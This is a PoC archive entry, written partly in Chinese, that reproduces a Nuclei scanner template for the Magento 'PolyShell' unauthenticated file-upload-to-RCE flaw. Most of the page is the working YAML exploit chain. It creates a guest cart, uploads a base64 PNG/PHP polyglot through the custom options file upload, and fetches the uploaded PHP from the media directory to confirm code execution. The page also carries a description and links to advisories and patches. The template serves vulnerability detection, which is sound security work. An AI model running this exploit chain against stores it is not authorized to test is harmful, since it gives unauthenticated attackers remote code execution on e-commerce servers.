---
title: 'magento-polyshell-rce: Magento PolyShell – Unauthenticated File Upload to RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Magento PolyShell
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/magento/magento-polyshell-rce.yaml
biupoc_url: https://poc.biu.life/ti/4kPltfbrBHZuCM0TBlCBG7vQG7ozceQAe54PxO54wba3DZ-ALQhERaLO_MwzQ0HCqKh9SOI_MEEog3fPvkuFSKqotTk057zT2RxQB20uvRG6qCCV2lgMrIAy3f34
references:
- https://sansec.io/research/magento-polyshell
- https://slcyber.io/research-center/magento-polyshell-unauthenticated-file-upload-to-rce-in-magento-apsb25-94/
- https://thehackernews.com/2026/03/magento-polyshell-flaw-enables.html
- https://www.bleepingcomputer.com/news/security/new-polyshell-flaw-allows-unauthenticated-rce-on-magento-e-stores/
- https://github.com/markshust/magento-polyshell-patch/
- https://helpx.adobe.com/security/products/magento/apsb25-94.html
- https://github.com/aregowe/magento2-module-polyshell-protection
- https://v-formation.io/blog/polyshell-the-unpatched-magento-zero-day-threatening-130000-online-stores
- https://cybersecuritynews.com/hackers-exploiting-magento/
- https://pentest-tools.com/vulnerabilities-exploits/magento-polyshell-unauthenticated-file-upload-to-rce_29096
---

# magento-polyshell-rce: Magento PolyShell – Unauthenticated File Upload to RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4kPltfbrBHZuCM0TBlCBG7vQG7ozceQAe54PxO54wba3DZ-ALQhERaLO_MwzQ0HCqKh9SOI_MEEog3fPvkuFSKqotTk057zT2RxQB20uvRG6qCCV2lgMrIAy3f34) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Magento PolyShell
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Magento lacks file type validation on custom product options file upload feature accessible via unauthenticated REST/GraphQL APIs. Attackers can upload arbitrary PHP files through guest cart endpoints without authentication. Files are stored in pub/media/custom_options/quote/ directory with predictable paths. If web server allows PHP execution in media directories, this leads to remote code execution.

## PoC

```yaml
id: magento-polyshell-rce

info:
  name: Magento PolyShell – Unauthenticated File Upload to RCE
  author: slcyber,DhiyaneshDk
  severity: critical
  description: |
    Magento lacks file type validation on custom product options file upload feature accessible via unauthenticated REST/GraphQL APIs. Attackers can upload arbitrary PHP files through guest cart endpoints without authentication. Files are stored in pub/media/custom_options/quote/ directory with predictable paths. If web server allows PHP execution in media directories, this leads to remote code execution.
  impact: |
    Unauthenticated attackers can upload PHP webshells disguised as PNG files and achieve remote code execution on the server.
  reference:
    - https://github.com/markshust/magento-polyshell-patch/
    - https://slcyber.io/research-center/magento-polyshell-unauthenticated-file-upload-to-rce-in-magento-apsb25-94/#about-assetnote
    - https://helpx.adobe.com/security/products/magento/apsb25-94.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10.0
    cwe-id: CWE-434,CWE-650
  metadata:
    verified: true
    max-request: 5
    shodan-query: html:"Magento_PageCache"
  tags: magento,file-upload,rce,intrusive

flow: http(1) && http(2) && http(3) && http(4)

variables:
  php_filename: "{{rand_base(10)}}.php"
  polyglot_b64: "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAAL3RFWHRDb21tZW50ACc8P3BocCBlY2hvICJSRVNVTFQ6IiAuICgyICogMTMzNyk7ID8+J0bMDMoAAAAPSURBVHgBAQQA+/8Ad/rpBEYCW5i/poUAAAAASUVORK5CYII="

http:
  - raw:
      - |
        POST /graphql HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"query": "{ products(search: \"\", pageSize: 1) { items { sku } } }"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "products","data")'
        condition: and
        internal: true

    extractors:
      - type: json
        name: product_sku
        internal: true
        json:
          - '.data.products.items[0].sku'

  - raw:
      - |
        POST /rest/default/V1/guest-carts HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
        internal: true

    extractors:
      - type: regex
        name: cart_id
        internal: true
        part: body
        group: 1
        regex:
          - '"([a-zA-Z0-9]+)"'

  - raw:
      - |
        POST /rest/default/V1/guest-carts/{{cart_id}}/items HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"cart_item":{"product_option":{"extension_attributes":{"custom_options":[{"extension_attributes":{"file_info":{"base64_encoded_data":"{{polyglot_b64}}","name":"{{php_filename}}","type":"image/png"}},"option_id":"12345","option_value":"file"}]}},"qty":1,"sku":"{{product_sku}}"}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "option_value","option_id")'
        condition: and
        internal: true

    extractors:
      - type: regex
        name: upload_subdir1
        internal: true
        part: body
        group: 1
        regex:
          - 'custom_options[\\/\\\\]+quote[\\/\\\\]+([a-zA-Z0-9]+)[\\/\\\\]'

      - type: regex
        name: upload_subdir2
        internal: true
        part: body
        group: 2
        regex:
          - 'custom_options[\\/\\\\]+quote[\\/\\\\]+([a-zA-Z0-9]+)[\\/\\\\]+([a-zA-Z0-9]+)[\\/\\\\]'

      - type: regex
        name: upload_filename
        internal: true
        part: body
        group: 3
        regex:
          - 'custom_options[\\/\\\\]+quote[\\/\\\\]+([a-zA-Z0-9]+)[\\/\\\\]+([a-zA-Z0-9]+)[\\/\\\\]+([a-zA-Z0-9]+\.php)'

  - raw:
      - |
        GET /pub/media/custom_options/quote/{{upload_subdir1}}/{{upload_subdir2}}/{{upload_filename}} HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /media/custom_options/quote/{{upload_subdir1}}/{{upload_subdir2}}/{{upload_filename}} HTTP/1.1
        Host: {{Hostname}}

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "RESULT:2674")'
        condition: and

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - 'RESULT:([0-9]+)'
# digest: 490a0046304402203b712fd0c6164edcfa108634243144bccf28d9c2b25dd77d37480930eae8ad7d022029ecf4f28fe6514a904358d86f0670fb62e3db8836480d899bc30ebee6e42b6f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_magento-polyshell-rce-magento-polyshell-unauthenticated-file-upload-to-rce.yaml`](../../pocs/2026/2026_magento-polyshell-rce-magento-polyshell-unauthenticated-file-upload-to-rce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/magento/magento-polyshell-rce.yaml
- https://sansec.io/research/magento-polyshell
- https://slcyber.io/research-center/magento-polyshell-unauthenticated-file-upload-to-rce-in-magento-apsb25-94/
- https://thehackernews.com/2026/03/magento-polyshell-flaw-enables.html
- https://www.bleepingcomputer.com/news/security/new-polyshell-flaw-allows-unauthenticated-rce-on-magento-e-stores/
- https://github.com/markshust/magento-polyshell-patch/
- https://helpx.adobe.com/security/products/magento/apsb25-94.html
- https://github.com/aregowe/magento2-module-polyshell-protection
- https://v-formation.io/blog/polyshell-the-unpatched-magento-zero-day-threatening-130000-online-stores
- https://cybersecuritynews.com/hackers-exploiting-magento/
- https://pentest-tools.com/vulnerabilities-exploits/magento-polyshell-unauthenticated-file-upload-to-rce_29096
